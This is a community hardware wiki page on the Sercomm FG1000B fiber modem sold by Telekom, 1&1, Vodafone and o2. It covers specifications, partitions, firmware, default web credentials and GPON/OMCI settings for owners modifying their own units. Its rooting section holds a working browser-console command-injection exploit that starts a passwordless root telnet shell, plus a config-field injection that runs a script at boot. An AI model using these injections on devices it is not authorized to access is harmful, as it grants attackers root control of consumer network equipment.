---
title: Sercomm FG1000B
has_children: false
alias: Telekom Glasfaser-Modem 2 (FG1000B.11)
parent: Sercomm
---

# Hardware Specifications

|                 |                                                                     |
| --------------- | ------------------------------------------------------------------- |
| Vendor/Brand    | Sercomm                                                             |
| Model           | FG1000B                                                             |
| ODM             | ✅                                                                  |
| Chipset         | [Broadcom BCM68360_B1](/chipset-broadcom)                           |
| Flash           | NAND 128 MB                                                         |
| RAM             | 256 MB                                                              |
| CPU             | Broadcom B53 Dual Core                                              |
| CPU Clock       | 1500MHz                                                             |
| Bootloader      | CFE                                                                 |
| Load addr       | 0x80000                                                             |
| 2.5GBaseT       | Yes                                                                 |
| PHY Ethernet    | RTL8221B                                                            |
| Optics          | LC/APC                                                              |
| IP address      | 192.168.1.1/24 or 192.168.100.1/24 (depending on the derivate)      |
| Web Gui         | ✅, login may be needed (depending on the derivate, see [Web UI credentials](#web-ui-credentials)) |
| SSH             | After enabling (see [Enabling SSH](#enabling-ssh))                  |
| Telnet          | After enabling (see [Enabling telnet/SSH/serial](#enabling-telnet-ssh-serial)) |
| Serial          | ✅, only TX                                                         |
| Serial baud     | 115200                                                              |
| Serial encoding | 8-N-1                                                               |
| Form Factor     | ONT                                                                 |

<OntDrawing name="sercomm-fg1000b" />

<ImageFigure file="fg1000b-11_rear.jpg" alt="Sercomm FG1000B.11" caption="Sercomm FG1000B.11 rear" />
<ImageFigure file="fg1000b-11_bottom.jpg" alt="Sercomm FG1000B.11 bottom" caption="Sercomm FG1000B.11 bottom" />
<ImageFigure file="fg1000b-11_side1.jpg" alt="Sercomm FG1000B.11 side 1" caption="Sercomm FG1000B.11 side 1" />
<ImageFigure file="fg1000b-11_side2.jpg" alt="Sercomm FG1000B.11 side 2" caption="Sercomm FG1000B.11 side 2" />

## Serial

See side2 picture for pin identification, use 112500 8-N-1
The ONT seems to only display output of the ROM CFE and flash CFE, but doesn't seem to allow interrupting the boot.

::: details Sercomm FG1000B.11 CFE boot dump
<<< ./serial_dump/fg1000b-11_boot_cfe.txt
:::

## Root procedure
[See the enable telnet/ssh section](#enabling-telnet-ssh-serial)

## List of software versions

| Firmware version | Firmware date | used by                       |
| ---------------- | ------------- | ----------------------------- |
| 090111.1.0.002   | 31.08.2021    | 1&1 (FG1000B.11)              |
| 090122.1.0.001   | 03.11.2022    | Vodafone (FG1000B.VF)         |
| 090133.1.0.003   | 11.09.2023    | o2/Telefonica (FG1000B.O2)    |
| 090144.1.0.001   |               | Deutsche Telekom (FG1000B.11) |
| 090144.1.0.004   |               | Deutsche Telekom (FG1000B.11) |
| 090144.1.0.006   |               | Deutsche Telekom (FG1000B.11) |
| 090144.1.0.009   | 23.05.2025    | Deutsche Telekom (FG1000B.11) |
| 090165.1.0.009   |               | Deutsche Telekom (FG1000B.11) |
| 090144.1.0.013   | 29.04.2026    | Deutsche Telekom (FG1000B.11) |
| 090165.1.0.013   |               | Deutsche Telekom (FG1000B.11) |

::: info Firmware downloads
Deutsche Telekom makes firmware update files available on their website: [Glasfaser-Modem firmware](https://www.telekom.de/hilfe/geraete/router/zubehoer/glasfaser-modem).
Both the original Glasfaser-Modem 2 (090144) and Glasfaser-Modem 2b (090165) use the same firmware image.
Note that the firmware files are encrypted, but there are some [scripts for decryption and unpacking](https://github.com/janh/gfm2-fw-tools).
:::

## List of partitions
`cat /proc/mtd`

| dev:   | size     | erasesize | name                 |
| ------ | -------- | --------- | -------------------- |
| mtd0:  | 00200000 | 00020000  | "CfeROM              |
| mtd1:  | 00400000 | 00020000  | "CfeRAM1             |
| mtd2:  | 00400000 | 00020000  | "CfeRAM2             |
| mtd3:  | 000a0000 | 00020000  | "FlashMAP            |
| mtd4:  | 000a0000 | 00020000  | "SN                  |
| mtd5:  | 00140000 | 00020000  | "Protect             |
| mtd6:  | 01b80000 | 00020000  | "Rootfs1             |
| mtd7:  | 00c80000 | 00020000  | "Lib1                |
| mtd8:  | 01b80000 | 00020000  | "Rootfs2             |
| mtd9:  | 00c80000 | 00020000  | "Lib2                |
| mtd10: | 000a0000 | 00020000  | "Bootflg             |
| mtd11: | 000a0000 | 00020000  | "Rootfs1_Info        |
| mtd12: | 000a0000 | 00020000  | "Lib1_Info           |
| mtd13: | 000a0000 | 00020000  | "Rootfs2_Info        |
| mtd14: | 000a0000 | 00020000  | "Lib2_Info           |
| mtd15: | 00280000 | 00020000  | "XMLConfig           |
| mtd16: | 00280000 | 00020000  | "Erasable_XML_CFG    |
| mtd17: | 00960000 | 00020000  | "AppData             |
| mtd18: | 00140000 | 00020000  | "Yaffs               |
| mtd19: | 010c0000 | 00020000  | "Reserve             |
| mtd20: | 00930000 | 0001f000  | "rootfs_ubifs        |
| mtd21: | 0029bf98 | 0001f000  | "filestruct_full.bin |
| mtd22: | 003bd000 | 0001f000  | "lib_squashfs        |

# Useful files and binaries

::: danger Warning
NAND MTD5 mounted as  `/tmp/var_link_dir/ft` contains all serial numbers and the MAC address of the ONT, please consider backing it up before performing any hack, files are: `customer_sn,gpon_sn,hw_version,mac_addr,pcba_sn`
:::

::: danger Warning
Calling the `board_init` binary directly or indirectly (via init script) when the board is already booted will cause NAND mtd 5, 15, 16 & 17 to be erased! 
Please back them up before any hacking! Recovery is possible if you hardware reset the device, enable the telnet and recreate the `customer_sn, gpon_sn, hw_version, mac_addr, pcba_sn` file on the `/tmp/var_link_dir/ft` volume which can be remounted as R/W `mount -o remount,rw /dev/mtdblock5 /tmp/var_link_dir/ft`.
:::

## Useful files
* `/etc/framework_init.sh` - is the main entry for the launch of the Sercomm framework by `/etc/rcS`

## Useful binaries
* `pb_ap` - monitors the `reset button`. If the button is pushed for longer than 10s it resets the ONT to factory default, otherwise it only reboots the device - Run at startup - no args

* `fw_image_ctl` - allows firmware upgrade, switch between `fw0` & `fw1`,reading firmware info, replicating between fw, deactivating image etc... - Options listed when called with no args

* `cmld_client`- manipulates the configuration 'DB' stored in /dev/mtd15, its output is in the XML format. The root element is "InternetGatewayDevice". A final '.' dot is needed to list all sub-elements. Example to get the device's full XML config ```cmld_client get_node InternetGatewayDevice.```. Listed elements with `writable="1"` can be changed with `set` and the node path. Elements marked as `dynamic="1"` have their value evaluated at the time you specifically call get on that specific node, `cmld_client get  InternetGatewayDevice.WANDevice.1.X_SC_GponInterfaceConfig.Status` - The daemon is run at startup - options listed when called with no args

* `cmd_agent` - strange daemon launched at startup during `/etc/rcS` that opens a `/tmp/cmd_client` sock file that listens to commands and executes them. - No args

* `statd` - daemon launched at boot which collects monitoring data from the ONT. - No args

* `ubusd` - ubusd is used to send message between processes, current ubus services are `cml,network-manager,smd`

* `smd` - daemon in charge of launching the `/opt/` plugin for each of the ONT's service like: `init, gpon, iptv, temperature, account, http, lan, network, syslog, system`. All is done in code which does not help hacking the device.

# Web UI credentials

## Deutsche Telekom (FG1000B.11)

The Deutsche Telekom variant does not require login credentials for the web interface on firmware 090144.1.0.001.

## 1&1 (FG1000B.11)

| Field    | Value                                                |
| -------- | ---------------------------------------------------- |
| Username | `1UND1`                                              |
| Password | `G6m%Z` followed by the last 5 digits of the GPON SN (Modem-ID on the sticker) |

<OntPassword variant="sercomm-fg1000b-1und1" />

## Vodafone (FG1000B.VF)

| Field    | Value                                                |
| -------- | ---------------------------------------------------- |
| Username | `vodafone`                                           |
| Password | Printed on the device label                          |

## o2/Telefonica (FG1000B.O2)

| Field    | Value                                                |
| -------- | ---------------------------------------------------- |
| Username | Not required (login page only asks for password)     |
| Password | Printed on the device label                          |

# Usage

## Enabling telnet/SSH/serial

The code below can be pasted in the browser's console after opening `http://192.168.100.1` (default ONT's web UI). This will enable telnet as root with no password on the device (same can be done with `/usr/sbin/sshd` binary). The below hack uses an injection on the `eventlog_applog_download.json` page, the commands can be injected in the request body's `applog_select` parameter and they are executed as superadmin (root).
```javascript
// Fetch a non csrf protected page to get a csrf token
await fetch("http://192.168.100.1/setup.cgi?next_file=statusandsupport/status.html").then(function (response) {
	return response.text();
}).then(function (html) {
	//inject the html response into a HTML DOM to parse it
    var el = document.createElement( 'html' );
    el.innerHTML = html;
	//The token is inserted into the first <script> tag of the page
    var es = el.getElementsByTagName( 'script' );
	var aText = es[0].text;
	//Add the csrf token in the document for other requests
    document.csrf_token = aText.match("'(.*)'")[1];
}).catch(function (err) {
	console.warn('Something went wrong.', err);
});

//use the csrf token to activate telnet with no login and a shell

fetch('http://192.168.100.1/data/statussupporteventlog_applog_download.json?_=1686211215966&csrf_token='+document.csrf_token, {
  method: 'POST',
  headers: {
    'Content-Type': 'application/x-www-form-urlencoded;charset=UTF-8'
  },
  body: 'applog_select=a;echo "#!/bin/sh" > /tmp/slogin;echo "export PATH=/bin:/sbin:/usr/bin:/usr/sbin" >> /tmp/slogin;echo "/bin/sh" >> /tmp/slogin;/bin/chmod 755 /tmp/slogin;/usr/sbin/telnetd -l /tmp/slogin'
})
.then(res => res.json())
.then(console.log)
```

### Simplified method (for 1&1/Vodafone/o2 variants, after web login)

After logging into the web interface, the following simplified command can be run in the browser console to enable telnet. The `page_data_send` function handles the `csrf_token` automatically:

```javascript
page_data_send("/data/statussupporteventlog_applog_download.json", 'applog_select=a;echo "#!/bin/sh" > /tmp/slogin;echo "export PATH=/bin:/sbin:/usr/bin:/usr/sbin" >> /tmp/slogin;echo "/bin/sh" >> /tmp/slogin;/bin/chmod 755 /tmp/slogin;/usr/sbin/telnetd -l /tmp/slogin')
```

## Enabling SSH

On the 1&1, Vodafone, and o2 variants (which have `/opt/lib/libsl_access_control.so`, unlike the DT variant), the SSH server can be enabled persistently:

```sh
cmld_client set InternetGatewayDevice.X_SC_Management.Server.SSHServer.Enable=1
cmld_client save
reboot
```

After reboot, connect with SSH using the same credentials as the web interface:
```sh
ssh -oHostKeyAlgorithms=+ssh-rsa -oKbdInteractiveAuthentication=no 1UND1@192.168.100.1
```
Replace `1UND1` with `vodafone` or `o2` depending on the variant, and adjust the IP address accordingly (o2 uses `192.168.1.1`).

::: warning Note
By default the SSH server runs a limited `sc_cli` shell. To get a full shell, first enable telnet, then run:
```sh
mount --bind /dev/null /bin/sc_cli
```
This restores normal SSH behavior with a full shell. This change is not persistent across reboots.
:::

### Access control page

The web interface has a hidden `Access Control` page that may allow enabling SSH/Telnet from the UI. It can be accessed directly at:
```
http://192.168.100.1/settings.html#sub=80
```
This page is commented out in the navigation menu but still functional.

## Boot-persistent telnet

There is a way to make a script call at boot to ensure telnet or other services start at boot if needed. It uses a hack from libsl_system.so where there is a `system(...)` call using a String from config, string must be <=12 char. The system call is supposed to set set hostname of the device for storage sharing.
In the example below, a `/data/up` shell script would be created (ensure it has execute rights, such as: `chmod 755`).
```
#First we need to add the missing entry
/usr/bin/cmld_client add InternetGatewayDevice.Services.StorageService. 1
#Then inject within the 12 character limit the hostname and a call to our script
/usr/bin/cmld_client set InternetGatewayDevice.Services.StorageService.1.X_SC_NetbiosName='a;/data/up&'
/usr/bin/cmld_client save
```

## Logging configuration
`syslogd` is configured via Config DB config `cmld_client get_node InternetGatewayDevice.X_SC_Management.Syslog.`. This config is read from the libsl_syslog.so plugin of smd daemon, which generates the `/tmp/lxxd/logd.conf` file and starts the daemon with it as parameter.

# GPON ONU status

## Getting the operational status of the ONU
```
/bin/gponctl getState
``` 

## Getting OLT vendor information
```
/usr/sbin/umci_ctl stack get olt_type
```
or
```
/usr/sbin/umci_ctl rg help
```

## Querying a particular OMCI ME
```
/usr/sbin/umci_ctl mib
```

## Getting/Setting Speed LAN Mode

This has been tested on the Telekom Germany Model of the FG1000B and has brought the desired success of increasing 
the pre-configured ethernet port speed (1G) to auto-negotiated 2.5G. This does not survive a reboot though.

```
/bin/ethctl eth0 media-type auto
```

# GPON/OMCI settings

Part of GPON config is done via the misc configuration loaded as first lib by the smd binary, the config can be seen here:
```
/usr/bin/cmld_client get_node InternetGatewayDevice.X_SC_MiscCfg.GPON.
```
Be aware the fields `OmciManageUniMask`, `PretendFwVersion` are initiated in the binary with respective value `01000000`, `0`.

## Getting/Setting ONU GPON Serial Number
Default value: 16 hex chars on the back of the ONT, starts with `53434F4DA`. The default S/N is the Modem-ID on the sticker.
You can test serial and/or ploam combinations using the command provided below. The password is Hex only and can be up to 36 characters long.
```
/bin/gponctl stop
/bin/gponctl setSnPwd --pwd 00-00-0X-XX-XX-XX-XX-XX-XX-XX --sn YY-YY-YY-YY-YY-YY-YY-YY
/bin/gponctl start
```

You can monitor status by running:
```
/bin/gponctl getstate
```

To save the serial number you need to re-mount `/tmp/var_link_dir/ft` as R/W and change the `gpon_sn` file (consider backing up of the folder before ANY action)
```
/bin/mount -o remount,rw /dev/mtdblock5 /tmp/var_link_dir/ft
echo "XXXXXXXXXXXXX" > /tmp/var_link_dir/ft/gpon_sn
/bin/mount -o remount,ro /dev/mtdblock5 /tmp/var_link_dir/ft
/sbin/reboot
```

## Getting/Setting ONU GPON PLOAM password

The PLOAM password can be set directly as text or hex (without `0x`) via the Web interface if shorter than 10 digits, otherwise a POST call to the URL provided below allows passwords longer than 10 digits (max is 36 characters). 
For example a 20-digit long hex password can be set with these commands:

```
curl -i -s -k -X $'POST' -H $'Content-Type: application/x-www-form-urlencoded' \
    -H $'Accept-Language: en-GB,en-US;q=0.9,en;q=0.8' \
    -d $'ploam_password=00000XXXXXXXXXXXXXXX' \
    $'http://192.168.100.1/ONT/client/data/Router.json'
```

Or via the CLI with:
```
/usr/bin/cmld_client set InternetGatewayDevice.WANDevice.1.X_SC_GponInterfaceConfig.X_SC_Password=00000XXXXXXXXXXXXXXX
/usr/bin/cmld_client save
```

## Getting/Setting ONU GPON LOID and LOID password
::: danger Warning
Not tested but seems to be used by the misc config at smd init
:::

```
/usr/bin/cmld_client set InternetGatewayDevice.X_SC_MiscCfg.GPON.LoIdPassword=

/usr/bin/cmld_client set InternetGatewayDevice.X_SC_MiscCfg.GPON.LoId=
```

## Getting/Setting OMCI software version (ME 7)
::: danger Warning
`get` works, `set` is not tested but seems to be used by the misc config at smd init
:::

```
/usr/bin/cmld_client get InternetGatewayDevice.X_SC_MiscCfg.GPON.OmciVersion
```
or via umci_ctl get/set tool (if the config overwrite OMCI or the other way around has not been tested)
```
/usr/sbin/umci_ctl mib get 7
```

## Getting/Setting OMCI hardware version (ME 256)
Default value: `Glasfaser.DTV1`
```
/bin/mount -o remount,rw /dev/mtdblock5 /tmp/var_link_dir/ft
echo "XXXXXXXXXXXXX" > /tmp/var_link_dir/ft/hw_version
/bin/mount -o remount,ro /dev/mtdblock5 /tmp/var_link_dir/ft
reboot
```
## Getting/Setting OMCI vendor ID (ME 256)
Default value: `53434F4D`
::: danger Warning
The `set` command is available for `Class_id`, `Entity_id`, `Index` and `Value` parameters, but has not been tested.
:::

```
/usr/sbin/umci_ctl mib get 256
```

## Getting/Setting OMCI equipment ID (ME 257)
::: danger Warning
The `set` command is available for `Class_id`, `Entity_id`, `Index` and `Value` parameters, but has not been tested.
:::

```
/usr/sbin/umci_ctl mib get 257
```

# Advanced settings

## Transferring files to the stick
Since neither `netcat`/`nc` nor `ftp`/`sftp`/`ftps` are available, the best option is to use `curl` to download files from a webserver on your network over HTTP only.
Additionaly a full version of `busybox` for ARM can be added in the /data partition and then use `nc` to pipe data in and out of the device.

## Backup of all partitions
`dd` can be used, as it is available on the device/default busybox to backup the efull nand via `/dev/mtd`

## Checking the currently active image
```
/usr/sbin/fw_ctl -s
```
The output includes a `current running fw` line.

## Booting to a different image
```
/usr/sbin/fw_ctl -c X
```
Where `X` is <0|1|3> and sets commit image; 3 commits current firmware.

## Cloning of image 0 into image 1
```
/usr/sbin/fw_ctl -r XXXX
```
Where `XXX` is <fw|lib> copy type <fw|lib> from current firmware to backup firmware.

## Setting management MAC
```
/bin/mount -o remount,rw /dev/mtdblock5 /tmp/var_link_dir/ft
echo "A095XXXXXXXX" > /tmp/var_link_dir/ft/mac_addr
/bin/mount -o remount,ro /dev/mtdblock5 /tmp/var_link_dir/ft
/sbin/reboot
```
The format is 12 hex digit without any `0x` or `:`

## Setting management IP
```
/usr/bin/cmld_client set InternetGatewayDevice.LANDevice.1.LANHostConfigManagement.IPInterface.1.IPInterfaceIPAddress=192.168.100.1
/usr/bin/cmld_client save
```

## Rebooting the ONU
Either via the public WebUi `http://192.168.100.1/ONT/client/html/content/config/problem_handling.html?lang=en`,  `Reboot` button or

```
/sbin/reboot
```
# Known Bugs
It seems `cmld_client get` can't return string values longer than 12 characters, even for field types mentioning string length. A walkaround is to use `get_node` on the parent element to get proper value ouput.

# Miscellaneous Links

- [FG1000B.11 - lafibre.info](https://lafibre.info/remplacer-bbox/test-glasfaser-modem-2-telekom-pour-remplacement-ont-2-5gbe-synchro-ok-ipv4-ok/)

# Other brand names

 - 1&1 Glasfaser Modem (FG1000B.11)
 - o2 Glasfaser Modem (FG1000B O2)
 - Telekom Glasfaser Modem 2 (FG1000B.11)
 - Vodafone Glasfaser Modem (FG1000B.VF)

# Credits
This whole documentation here was made possible thanks to the time invested into reverse engineering by @hwti and the rest of the folks from the forum mentioned in the links section of this page. Thanks a lot!

